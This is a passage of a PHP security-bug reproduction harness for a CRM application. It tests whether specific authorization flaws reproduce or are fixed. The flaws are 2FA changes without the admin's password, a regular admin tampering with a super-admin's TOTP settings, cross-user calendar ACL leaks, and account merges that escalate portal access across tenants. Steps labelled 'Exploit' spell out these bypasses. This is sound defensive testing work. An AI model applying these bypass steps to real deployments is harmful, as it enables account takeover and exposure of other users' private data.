    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_29_ID,
        'status' => $status,
        'expected' => 'Active user fresh recovery succeeds (positive control); deactivated user, '
            . 'passwordRecoveryForInternalUsersDisabled=true, passwordRecoveryForAdminDisabled=true, '
            . 'and 10-day-old expired requests are all rejected with user password hashes unchanged.',
        'actual' => sprintf(
            'posControl(ok=%s, err=%s); deactivated(blocked=%s, hashMutated=%s); '
            . 'internalPolicyDisabled(blocked=%s, hashMutated=%s); '
            . 'adminPolicyDisabled(blocked=%s, hashMutated=%s); '
            . 'expired10d(blocked=%s, hashMutated=%s, hasExpiresAt=%s).',
            $posOk ? 'YES' : 'NO',
            $posErr ?? 'none',
            $deactBlocked ? 'YES' : 'NO',
            $deactHashMutated ? 'YES' : 'NO',
            $policyBlocked ? 'YES' : 'NO',
            $policyHashMutated ? 'YES' : 'NO',
            $policyAdminBlocked ? 'YES' : 'NO',
            $policyAdminHashMutated ? 'YES' : 'NO',
            $expiredBlocked ? 'YES' : 'NO',
            $expiredHashMutated ? 'YES' : 'NO',
            $hasExpiresAtCol ? 'YES' : 'NO',
        ),
        'evidence' => [
            'posOk' => $posOk,
            'posErr' => $posErr,
            'deactBlocked' => $deactBlocked,
            'deactErr' => $deactErr,
            'deactHashMutated' => $deactHashMutated,
            'policyBlocked' => $policyBlocked,
            'policyErr' => $policyErr,
            'policyHashMutated' => $policyHashMutated,
            'policyAdminBlocked' => $policyAdminBlocked,
            'policyAdminErr' => $policyAdminErr,
            'policyAdminHashMutated' => $policyAdminHashMutated,
            'expiredBlocked' => $expiredBlocked,
            'expiredErr' => $expiredErr,
            'expiredHashMutated' => $expiredHashMutated,
            'hasExpiresAtCol' => $hasExpiresAtCol,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-30: `UserSecurity\Service::update()` skips admin password verification when updating
 * another user (`if (!$this->user->isEffectiveAdmin() || $this->user->getId() === $id)`),
 * and `read()`, `update()`, and `getTwoFactorUserSetupData()` allow a regular `admin` to
 * read, disable, or overwrite a `super-admin`'s TOTP 2FA configuration.
 *
 * @return array<string, mixed>
 */
function runBug30UserSecuritySkipsAdminPasswordAndSuperAdmin2fa(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_30_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $regAdminUserName = 'repro_bug30_reg_admin';
    $regAdminPass = 'Bug30RegAdmin!123';
    $superAdminCtrlUserName = 'repro_bug30_super_ctrl';
    $superAdminCtrlPass = 'Bug30SuperCtrl!123';
    $superAdminSecretOriginal = 'KRSXG5CTMVRXEZLU';
    $victimSecretOriginal = 'JBSWY3DPEHPK3PXP';

    /** @var User $regAdmin */
    $regAdmin = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => $regAdminUserName,
        'firstName' => 'QA',
        'lastName' => 'Bug30RegAdmin',
        User::FIELD_PASSWORD => $passwordHash->hash($regAdminPass),
        User::FIELD_TYPE => User::TYPE_ADMIN,
        User::FIELD_IS_ACTIVE => true,
    ]);

    $victim = reproCreateRegularUserWithRole($setupApp, 'repro_bug30_victim', 'Bug30Victim!123', []);

    /** @var User $superAdmin */
    $superAdmin = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug30_super_admin',
        'firstName' => 'QA',
        'lastName' => 'Bug30SuperAdmin',
        User::FIELD_PASSWORD => $passwordHash->hash('Bug30SuperAdmin!123'),
        User::FIELD_TYPE => User::TYPE_SUPER_ADMIN,
        User::FIELD_IS_ACTIVE => true,
    ]);

    // Separate super-admin without 2FA enabled for Positive Control B (super-admin managing regular admin).
    $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => $superAdminCtrlUserName,
        'firstName' => 'QA',
        'lastName' => 'Bug30SuperCtrl',
        User::FIELD_PASSWORD => $passwordHash->hash($superAdminCtrlPass),
        User::FIELD_TYPE => User::TYPE_SUPER_ADMIN,
        User::FIELD_IS_ACTIVE => true,
    ]);

    /** @var UserDataRepository $userDataRepo */
    $userDataRepo = $em->getRepository(UserData::ENTITY_TYPE);

    $seedTotp2fa = static function (
        EntityManager $em,
        UserDataRepository $repo,
        string $userId,
        string $secret,
    ): void {
        $ud = $repo->getByUserId($userId);
        if ($ud === null) {
            throw new RuntimeException("UserData not found for user '{$userId}'.");
        }
        $ud->set('auth2FA', true);
        $ud->set('auth2FAMethod', 'Totp');
        $ud->set('auth2FATotpSecret', $secret);
        $em->saveEntity($ud);
    };

    $readUserDataRow = static function (EntityManager $em, string $userId): array {
        $ud = $em->getRDBRepository(UserData::ENTITY_TYPE)
            ->where(['userId' => $userId])
            ->findOne();
        if ($ud === null) {
            throw new RuntimeException("user_data row missing for user '{$userId}'.");
        }

        return [
            'auth2fa' => (bool) $ud->get('auth2FA') ? 1 : 0,
            'method' => (string) ($ud->get('auth2FAMethod') ?? ''),
            'secret' => (string) ($ud->get('auth2FATotpSecret') ?? ''),
        ];
    };

    $seedTotp2fa($em, $userDataRepo, $victim->getId(), $victimSecretOriginal);
    $seedTotp2fa($em, $userDataRepo, $superAdmin->getId(), $superAdminSecretOriginal);

    $restoreCfg = reproSetTempConfig($setupApp, [
        'auth2FA' => true,
        'auth2FAMethodList' => ['Totp'],
    ]);

    try {
        $adminApp = reproBootAuthenticatedApp($applicationParams, $regAdminUserName, $regAdminPass);
        /** @var UserSecurityService $secService */
        $secService = $adminApp->getInjectableFactory()->create(UserSecurityService::class);

        // Scenario A: Regular admin updates another user's 2FA using a WRONG password.
        $wrongPassBlocked = false;
        try {
            $secService->update($victim->getId(), (object) [
                'password' => 'COMPLETELY_WRONG_PASSWORD_999',
                'auth2FA' => false,
            ]);
        } catch (Forbidden) {
            $wrongPassBlocked = true;
        }
        $victimRowAfterWrong = $readUserDataRow($em, $victim->getId());
        $victimDisabledByWrongPass = $victimRowAfterWrong['auth2fa'] === 0;

        // Positive Control A: Re-enable victim 2FA, verify legitimate admin reset with REAL password succeeds.
        $seedTotp2fa($em, $userDataRepo, $victim->getId(), $victimSecretOriginal);
        $validResetOk = false;
        try {
            $secService->update($victim->getId(), (object) [
                'password' => $regAdminPass,
                'auth2FA' => false,
            ]);
            $validResetOk = $readUserDataRow($em, $victim->getId())['auth2fa'] === 0;
        } catch (Throwable) {
            $validResetOk = false;
        }

        // Scenario B0: Regular admin tries to read super-admin's 2FA status via read().
        $superReadBlocked = false;
        try {
            $secService->read($superAdmin->getId());
        } catch (Forbidden) {
            $superReadBlocked = true;
        }

        // Scenario B1: Regular admin tries to disable super-admin's 2FA (with regular admin's real password).
        $superDisableBlocked = false;
        try {
            $secService->update($superAdmin->getId(), (object) [
                'password' => $regAdminPass,
                'auth2FA' => false,
            ]);
        } catch (Forbidden) {
            $superDisableBlocked = true;
        }
        $superRowAfterDisable = $readUserDataRow($em, $superAdmin->getId());
        $superDisabledByRegAdmin = $superRowAfterDisable['auth2fa'] === 0;

        // Scenario B2: Regular admin tries to overwrite super-admin's TOTP secret via getTwoFactorUserSetupData().
        $superSetupBlocked = false;
        try {
            $secService->getTwoFactorUserSetupData($superAdmin->getId(), (object) [
                'password' => $regAdminPass,
                'auth2FAMethod' => 'Totp',
            ]);
        } catch (Forbidden) {
            $superSetupBlocked = true;
        }
        $superRowAfterSetup = $readUserDataRow($em, $superAdmin->getId());
        $superSecretMutated = $superRowAfterSetup['secret'] !== $superAdminSecretOriginal;

        // Positive Control B (run after regAdmin scenarios): Super-admin CAN read & disable regular admin 2FA.
        $seedTotp2fa($em, $userDataRepo, $regAdmin->getId(), 'MZXW6YTBOI======');
        $superAdminControlOk = false;
        try {
            $superAdminApp = reproBootAuthenticatedApp(
                $applicationParams,
                $superAdminCtrlUserName,
                $superAdminCtrlPass
            );
            /** @var UserSecurityService $superAdminSecSvc */
            $superAdminSecSvc = $superAdminApp->getInjectableFactory()->create(UserSecurityService::class);
            $regAdminRead = $superAdminSecSvc->read($regAdmin->getId());
            $superAdminSecSvc->update($regAdmin->getId(), (object) [
                'password' => $superAdminCtrlPass,
                'auth2FA' => false,
            ]);
            $superAdminControlOk = (bool) ($regAdminRead->auth2FA ?? false)
                && $readUserDataRow($em, $regAdmin->getId())['auth2fa'] === 0;
        } catch (Throwable) {
            $superAdminControlOk = false;
        }
    } finally {
        $restoreCfg();
    }

    $anyBypass = !$wrongPassBlocked
        || $victimDisabledByWrongPass
        || !$superReadBlocked
        || !$superDisableBlocked
        || $superDisabledByRegAdmin
        || !$superSetupBlocked
        || $superSecretMutated;

    if (!$validResetOk || !$superAdminControlOk) {
        $status = 'ERROR';
    } elseif ($anyBypass) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_30_ID,
        'status' => $status,
        'expected' => 'Regular admin can disable a regular user 2FA with their real password, and super-admin '
            . 'can read/disable a regular admin 2FA (positive controls); regular admin is rejected with wrong '
            . 'password and forbidden from reading, disabling, or overwriting a super-admin TOTP 2FA config.',
        'actual' => sprintf(
            'controls(validReset=%s, superAdminCtrl=%s); wrongPass(blocked=%s, disabled=%s); '
            . 'superAdminRead(blocked=%s); superAdminDisable(blocked=%s, disabled=%s); '
            . 'superAdminSetup(blocked=%s, secretMutated=%s).',
            $validResetOk ? 'YES' : 'NO',
            $superAdminControlOk ? 'YES' : 'NO',
            $wrongPassBlocked ? 'YES' : 'NO',
            $victimDisabledByWrongPass ? 'YES' : 'NO',
            $superReadBlocked ? 'YES' : 'NO',
            $superDisableBlocked ? 'YES' : 'NO',
            $superDisabledByRegAdmin ? 'YES' : 'NO',
            $superSetupBlocked ? 'YES' : 'NO',
            $superSecretMutated ? 'YES' : 'NO',
        ),
        'evidence' => [
            'regAdminId' => $regAdmin->getId(),
            'validResetOk' => $validResetOk,
            'superAdminControlOk' => $superAdminControlOk,
            'wrongPassBlocked' => $wrongPassBlocked,
            'victimDisabledByWrongPass' => $victimDisabledByWrongPass,
            'superReadBlocked' => $superReadBlocked,
            'superDisableBlocked' => $superDisableBlocked,
            'superDisabledByRegAdmin' => $superDisabledByRegAdmin,
            'superSetupBlocked' => $superSetupBlocked,
            'superSecretMutated' => $superSecretMutated,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-31: `Modules\Crm\Tools\Activities\UpcomingService::get()` builds its query with
 * `->forUser($targetUser)->withStrictAccessControl()` (evaluating the TARGET user's ACL
 * instead of the CALLER's ACL) and reloads records via raw `getEntityById()` with zero
 * `$this->acl->checkEntityRead()`, leaking other users' private Meetings & Tasks.
 *
 * @return array<string, mixed>
 */
function runBug31ActivitiesUpcomingCrossUserAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_31_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $sharedTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG31_SHARED_TEAM']);

    $victim = reproCreateRegularUserWithRole($setupApp, 'repro_bug31_victim', 'Bug31Victim!123', [
        Meeting::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all'],
        Task::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all'],
    ]);
    $victim->set('teamsIds', [$sharedTeam->getId()]);
    $em->saveEntity($victim);

    $callerUserName = 'repro_bug31_caller';
    $callerPass = 'Bug31Caller!123';
    $caller = reproCreateRegularUserWithRole($setupApp, $callerUserName, $callerPass, [
        Meeting::ENTITY_TYPE => ['create' => 'yes', 'read' => 'team', 'edit' => 'own'],
        Task::ENTITY_TYPE => ['create' => 'yes', 'read' => 'own', 'edit' => 'own'],
        User::ENTITY_TYPE => ['read' => 'all'],
    ], [
        'userCalendarPermission' => 'all',
        'userPermission' => 'all',
    ]);
    $caller->set('teamsIds', [$sharedTeam->getId()]);
    $em->saveEntity($caller);

    $nowTs = time();
    $start1 = gmdate('Y-m-d H:i:s', $nowTs + 3600);
    $end1 = gmdate('Y-m-d H:i:s', $nowTs + 7200);

    // Private victim Meeting (no shared team) -> caller has Meeting: read=team so MUST NOT see it.
    $victimMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG31_VICTIM_CONFIDENTIAL_MEETING',
        'description' => 'BUG31_SECRET_BOARD_AGENDA',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => $start1,
        'dateEnd' => $end1,
        'assignedUserId' => $victim->getId(),
    ]);

    // Private victim Task -> caller has Task: read=own so MUST NOT see it.
    $victimTask = $em->createEntity(Task::ENTITY_TYPE, [
        'name' => 'BUG31_VICTIM_CONFIDENTIAL_TASK',
        'description' => 'BUG31_SECRET_EXEC_ACTION',
        'status' => Task::STATUS_NOT_STARTED,
        'dateStart' => $start1,
        'dateEnd' => $end1,
        'assignedUserId' => $victim->getId(),
    ]);

    // Cross-user positive control: victim's Meeting in $sharedTeam -> caller HAS Meeting: read=team so MUST see it.
    $sharedTeamVictimMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG31_VICTIM_SHARED_TEAM_MEETING',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => $start1,
        'dateEnd' => $end1,
        'assignedUserId' => $victim->getId(),
        'teamsIds' => [$sharedTeam->getId()],
    ]);

    $callerMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG31_CALLER_OWN_MEETING',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => $start1,
        'dateEnd' => $end1,
        'assignedUserId' => $caller->getId(),
    ]);

    $callerApp = reproBootAuthenticatedApp($applicationParams, $callerUserName, $callerPass);
    /** @var Acl $callerAcl */
    $callerAcl = $callerApp->getContainer()->getByClass(Acl::class);
    $callerCanReadVictimMeeting = $callerAcl->checkEntityRead($victimMeeting);
    $callerCanReadVictimTask = $callerAcl->checkEntityRead($victimTask);
    $callerCanReadSharedMeeting = $callerAcl->checkEntityRead($sharedTeamVictimMeeting);
    $callerCanReadOwnMeeting = $callerAcl->checkEntityRead($callerMeeting);

    /** @var UpcomingService $upcomingService */
    $upcomingService = $callerApp->getInjectableFactory()->create(UpcomingService::class);
    $upcomingParams = new UpcomingParams(
        offset: 0,
        maxSize: 50,
        futureDays: 2,
        entityTypeList: [Meeting::ENTITY_TYPE, Task::ENTITY_TYPE],
    );

    // Positive control A: caller fetches their own upcoming activities.
    $ownCollection = $upcomingService->get($caller->getId(), $upcomingParams);
    $ownIds = [];
    foreach ($ownCollection->getCollection() as $e) {
        $ownIds[] = $e->getId();
    }
    $ownControlFound = in_array($callerMeeting->getId(), $ownIds, true);

    // Exploit + Positive control B: caller requests victim's upcoming activities.
    // Caller MUST still see $sharedTeamVictimMeeting (total=1), and MUST NOT see private $victimMeeting/$victimTask.
    $victimReturnedIds = [];
    $victimReturnedNames = [];
    $victimReportedTotal = 0;
    $victimThrewForbidden = false;
    try {
        $victimCollection = $upcomingService->get($victim->getId(), $upcomingParams);
        $victimReportedTotal = (int) ($victimCollection->getTotal() ?? 0);
        foreach ($victimCollection->getCollection() as $e) {
            $victimReturnedIds[] = $e->getId();
            $victimReturnedNames[] = (string) $e->get('name');
        }
    } catch (Forbidden) {
        $victimThrewForbidden = true;
    }

    $crossUserSharedControlFound = in_array($sharedTeamVictimMeeting->getId(), $victimReturnedIds, true);
    $leakedVictimMeeting = in_array($victimMeeting->getId(), $victimReturnedIds, true);
    $leakedVictimTask = in_array($victimTask->getId(), $victimReturnedIds, true);
    $leakedVictimCount = !$victimThrewForbidden && $victimReportedTotal > 1;

    $sanityOk = !$callerCanReadVictimMeeting
        && !$callerCanReadVictimTask
        && $callerCanReadSharedMeeting
        && $callerCanReadOwnMeeting
        && $ownControlFound
        && !$victimThrewForbidden
        && $crossUserSharedControlFound;

    if (!$sanityOk) {
        $status = 'ERROR';
    } elseif ($leakedVictimMeeting || $leakedVictimTask || $leakedVictimCount) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_31_ID,
        'status' => $status,
        'expected' => 'Caller with userCalendarPermission=all, Meeting read=team, Task read=own sees own Meeting '
            . 'and victim shared-team Meeting (positive controls, total=1), while UpcomingService::get($victimId) '
            . 'must NOT return unreadable private victim Meetings, Tasks, or inflate total > 1.',
        'actual' => sprintf(
            'sanityOk=%s (ownControl=%s, crossUserSharedControl=%s, canReadVictimMtg=%s, canReadVictimTask=%s, '
            . 'canReadSharedMtg=%s); victimQuery(threwForbidden=%s, total=%d, leakedMeeting=%s, leakedTask=%s, returned=[%s]).',
            $sanityOk ? 'YES' : 'NO',
            $ownControlFound ? 'YES' : 'NO',
            $crossUserSharedControlFound ? 'YES' : 'NO',
            $callerCanReadVictimMeeting ? 'YES' : 'NO',
            $callerCanReadVictimTask ? 'YES' : 'NO',
            $callerCanReadSharedMeeting ? 'YES' : 'NO',
            $victimThrewForbidden ? 'YES' : 'NO',
            $victimReportedTotal,
            $leakedVictimMeeting ? 'YES' : 'NO',
            $leakedVictimTask ? 'YES' : 'NO',
            implode(', ', $victimReturnedNames),
        ),
        'evidence' => [
            'callerCanReadVictimMeeting' => $callerCanReadVictimMeeting,
            'callerCanReadVictimTask' => $callerCanReadVictimTask,
            'callerCanReadSharedMeeting' => $callerCanReadSharedMeeting,
            'callerCanReadOwnMeeting' => $callerCanReadOwnMeeting,
            'ownControlFound' => $ownControlFound,
            'crossUserSharedControlFound' => $crossUserSharedControlFound,
            'victimThrewForbidden' => $victimThrewForbidden,
            'victimReportedTotal' => $victimReportedTotal,
            'leakedVictimCount' => $leakedVictimCount,
            'leakedVictimMeeting' => $leakedVictimMeeting,
            'leakedVictimTask' => $leakedVictimTask,
            'victimReturnedIds' => $victimReturnedIds,
            'victimReturnedNames' => $victimReturnedNames,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-32: `Core\Action\Actions\Merge\Merger::mergeLinks()` relates ALL MANY_MANY/HAS_MANY/HAS_CHILDREN
 * relations from Source onto Target via raw ORM with zero ACL checks — silently attaching Source's
 * Portal User to Target Account (cross-tenant Portal read escalation), attaching forbidden `teams`,
 * reparenting unreadable `Opportunity` records, and via `updateNotes()` bulk-reparenting unreadable
 * `Note` records (`TYPE_EMAIL_RECEIVED` linked to a `read=no` `Email`).
 *
 * @return array<string, mixed>
 */
function runBug32MergeLinksBypassAclAndPortalCrossTenant(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_32_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $pdo = $em->getPDO();
    $passwordHash = new PasswordHash($config);

    // Decouple the 4 forbidden-relation vectors into 4 independent (source, target) Account merge pairs
    // so a partial fix throwing Forbidden on one link cannot roll back and mask the other three vectors.
    $adminTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG32_ADMIN_ONLY_TEAM']);
    $otherOwner = reproCreateRegularUserWithRole($setupApp, 'repro_bug32_other_owner', 'Bug32Other!123', [
        Opportunity::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Email::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
    ]);

    // Pair 1 (Portal cross-tenant): sourcePortalAcc has ONLY portalUserA; targetPortalAcc owns TenantB Case.
    $sourcePortalAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Source Portal Account TenantA',
    ]);
    $targetPortalAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Target Portal Account TenantB',
    ]);
    $targetSecretCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG32 TenantB Confidential Case',
        'accountId' => $targetPortalAcc->getId(),
    ]);

    $portalRole = $em->createEntity(PortalRole::ENTITY_TYPE, [
        'name' => 'repro_bug32_portal_role',
        'data' => (object) [
            Account::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
            ],
            CaseObj::ENTITY_TYPE => (object) [
                Table::ACTION_READ => PortalTable::LEVEL_ACCOUNT,
            ],
        ],
    ]);
    $portal = $em->createEntity(Portal::ENTITY_TYPE, [
        'name' => 'BUG32 Portal',
        'isActive' => true,
        'customId' => 'bug32portal',
        'portalRolesIds' => [$portalRole->getId()],
    ]);
    $portalContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug32',
        'lastName' => 'TenantAPortalContact',
        'accountId' => $sourcePortalAcc->getId(),
    ]);
    /** @var User $portalUserACreated */
    $portalUserACreated = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug32_portal_a',
        'firstName' => 'Bug32',
        'lastName' => 'PortalA',
        User::FIELD_PASSWORD => $passwordHash->hash('Bug32Portal!123'),
        User::FIELD_TYPE => User::TYPE_PORTAL,
        User::FIELD_IS_ACTIVE => true,
        'contactId' => $portalContact->getId(),
        'accountsIds' => [$sourcePortalAcc->getId()],
        'portalsIds' => [$portal->getId()],
        'portalRolesIds' => [$portalRole->getId()],
    ]);
    /** @var ?User $portalUserA */
    $portalUserA = $em->getRDBRepositoryByClass(User::class)->getById($portalUserACreated->getId());
    if ($portalUserA === null) {
        throw new RuntimeException('Failed to fetch created BUG-32 portal user.');
    }

    // Pair 2 (edit=no teams): sourceTeamAcc has ONLY $adminTeam; targetTeamAcc is clean.
    $sourceTeamAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Source Team Account',
        'teamsIds' => [$adminTeam->getId()],
    ]);
    $targetTeamAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Target Team Account',
    ]);

    // Pair 3 (unreadable Opportunity): sourceOppAcc has ONLY $secretOpp; targetOppAcc is clean.
    $sourceOppAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Source Opp Account',
    ]);
    $targetOppAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Target Opp Account',
    ]);
    $secretOpp = $em->createEntity(Opportunity::ENTITY_TYPE, [
        'name' => 'BUG32 Unreadable Executive Opportunity',
        'accountId' => $sourceOppAcc->getId(),
        'assignedUserId' => $otherOwner->getId(),
    ]);

    // Pair 4 (updateNotes() ACL bypass): sourceNoteAcc has ONLY an unreadable Note::TYPE_EMAIL_RECEIVED
    // linked via `related` to a read=no Email (Email has no parentId on sourceNoteAcc to decouple updateNotes()).
    $sourceNoteAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Source Note Account',
    ]);
    $targetNoteAcc = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG32 Target Note Account',
    ]);
    $secretEmail = $em->createEntity(Email::ENTITY_TYPE, [
        'name' => 'BUG32 Forbidden Executive Email',
        'status' => Email::STATUS_ARCHIVED,
        'assignedUserId' => $otherOwner->getId(),
    ]);
    $secretEmailNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_EMAIL_RECEIVED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $sourceNoteAcc->getId(),
        'relatedType' => Email::ENTITY_TYPE,
        'relatedId' => $secretEmail->getId(),
        'data' => (object) ['emailName' => 'BUG32 Forbidden Executive Email'],
    ]);

    // Separate clean accounts for positive control (valid merge must still move authorized Contact & readable Post Note).
    $cleanSource = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG32 Clean Source Account']);
    $cleanTarget = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG32 Clean Target Account']);
    $cleanContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug32',
        'lastName' => 'CleanContact',
        'accountId' => $cleanSource->getId(),
    ]);
    $cleanPostNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $cleanSource->getId(),
        'post' => 'BUG32 Readable Public Account Note',
    ]);

    $lowUserName = 'repro_bug32_low_user';
    $lowPass = 'Bug32Low!123';
    $lowUser = reproCreateRegularUserWithRole($setupApp, $lowUserName, $lowPass, [
        Account::ENTITY_TYPE => [
            'create' => 'yes',
            'read' => 'all',
            'edit' => 'all',
            'delete' => 'all',
            'stream' => 'all',
        ],
        Contact::ENTITY_TYPE => ['read' => 'all', 'edit' => 'all'],
        Opportunity::ENTITY_TYPE => ['read' => 'own', 'edit' => 'own'],
        Email::ENTITY_TYPE => ['read' => 'no'],
        CaseObj::ENTITY_TYPE => ['read' => 'all'],
    ], [
        'portalPermission' => 'no',
        'assignmentPermission' => 'no',
        Role::FIELD_FIELD_DATA => (object) [
            Account::ENTITY_TYPE => (object) [
                'teams' => (object) ['read' => 'yes', 'edit' => 'no'],
            ],
        ],
    ]);

    /** @var UserAclManagerProvider $aclManagerProvider */
    $aclManagerProvider = $setupApp->getInjectableFactory()->create(UserAclManagerProvider::class);
    $portalAclBefore = $aclManagerProvider->get($portalUserA);
    $portalCanReadTargetCaseBefore = $portalAclBefore->checkEntityRead($portalUserA, $targetSecretCase);

    $lowApp = reproBootAuthenticatedApp($applicationParams, $lowUserName, $lowPass);
    /** @var Acl $lowAcl */
    $lowAcl = $lowApp->getContainer()->getByClass(Acl::class);
    $lowCanReadSecretOpp = $lowAcl->checkEntityRead($secretOpp);
    $lowCanEditAccountTeams = $lowAcl->checkField(Account::ENTITY_TYPE, 'teams', Table::ACTION_EDIT);
    $lowCanReadSecretEmailNote = $lowAcl->checkEntityRead($secretEmailNote);
    $lowCanReadCleanPostNote = $lowAcl->checkEntityRead($cleanPostNote);

    /** @var Merger $merger */
    $merger = $lowApp->getInjectableFactory()->create(Merger::class);

    // Positive control: merging clean accounts moves authorized Contact AND readable Post Note.
    $cleanMergeOk = false;
    try {
        $merger->process(
            new ActionParams(Account::ENTITY_TYPE, $cleanTarget->getId()),
            [$cleanSource->getId()],
            (object) ['name' => 'BUG32 Clean Target Account']
        );
        $reloadedCleanContact = $em->getEntityById(Contact::ENTITY_TYPE, $cleanContact->getId());
        $stmtCleanNote = $pdo->prepare('SELECT parent_id FROM note WHERE id = ?');
        $stmtCleanNote->execute([$cleanPostNote->getId()]);
        $cleanNoteParentAfter = (string) ($stmtCleanNote->fetchColumn() ?: '');
        $cleanMergeOk = $lowCanReadCleanPostNote
            && $reloadedCleanContact !== null
            && $reloadedCleanContact->get('accountId') === $cleanTarget->getId()
            && $cleanNoteParentAfter === $cleanTarget->getId();
    } catch (Throwable) {
        $cleanMergeOk = false;
    }

    // Exploit Pair 1: merge sourcePortalAcc (Portal Tenant A) into targetPortalAcc (Tenant B).
    $portalMergeForbidden = false;
    try {
        $merger->process(
            new ActionParams(Account::ENTITY_TYPE, $targetPortalAcc->getId()),
            [$sourcePortalAcc->getId()],
            (object) ['name' => 'BUG32 Target Portal Account TenantB']
        );
    } catch (Forbidden) {
        $portalMergeForbidden = true;
    }

    // Exploit Pair 2: merge sourceTeamAcc (edit=no AdminTeam) into targetTeamAcc.
    $teamMergeForbidden = false;
    try {
        $merger->process(
            new ActionParams(Account::ENTITY_TYPE, $targetTeamAcc->getId()),
            [$sourceTeamAcc->getId()],
            (object) ['name' => 'BUG32 Target Team Account']
        );
    } catch (Forbidden) {
        $teamMergeForbidden = true;
    }

    // Exploit Pair 3: merge sourceOppAcc (unreadable Opportunity) into targetOppAcc.
    $oppMergeForbidden = false;
    try {
        $merger->process(
            new ActionParams(Account::ENTITY_TYPE, $targetOppAcc->getId()),
            [$sourceOppAcc->getId()],
            (object) ['name' => 'BUG32 Target Opp Account']
        );
    } catch (Forbidden) {
        $oppMergeForbidden = true;
    }

    // Exploit Pair 4: merge sourceNoteAcc (unreadable EmailReceived Note) into targetNoteAcc.
    $noteMergeForbidden = false;
    try {
        $merger->process(
            new ActionParams(Account::ENTITY_TYPE, $targetNoteAcc->getId()),
            [$sourceNoteAcc->getId()],
            (object) ['name' => 'BUG32 Target Note Account']
        );
    } catch (Forbidden) {
        $noteMergeForbidden = true;
    }

    // Inspect DB relations across all 4 independent merge targets.
    $stmtPortalLink = $pdo->prepare(
        'SELECT COUNT(*) FROM account_portal_user WHERE account_id = ? AND user_id = ? AND deleted = 0'
    );
    $stmtPortalLink->execute([$targetPortalAcc->getId(), $portalUserA->getId()]);
    $portalLinkedToTarget = (int) $stmtPortalLink->fetchColumn() > 0;

    $stmtTeamLink = $pdo->prepare(
        "SELECT COUNT(*) FROM entity_team WHERE entity_id = ? AND entity_type = 'Account' AND team_id = ? AND deleted = 0"
    );
    $stmtTeamLink->execute([$targetTeamAcc->getId(), $adminTeam->getId()]);
    $adminTeamLinkedToTarget = (int) $stmtTeamLink->fetchColumn() > 0;

    $stmtOppAccount = $pdo->prepare('SELECT account_id FROM opportunity WHERE id = ?');
    $stmtOppAccount->execute([$secretOpp->getId()]);
    $secretOppAccountAfter = (string) ($stmtOppAccount->fetchColumn() ?: '');
    $secretOppReparentedToTarget = $secretOppAccountAfter === $targetOppAcc->getId();

    $stmtNoteParent = $pdo->prepare('SELECT parent_id FROM note WHERE id = ?');
    $stmtNoteParent->execute([$secretEmailNote->getId()]);
    $secretNoteParentAfter = (string) ($stmtNoteParent->fetchColumn() ?: '');
    $secretEmailNoteReparented = $secretNoteParentAfter === $targetNoteAcc->getId();

    // Reload portalUserA & clear ACL cache to prove real cross-tenant Portal read escalation.
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($portalUserA);
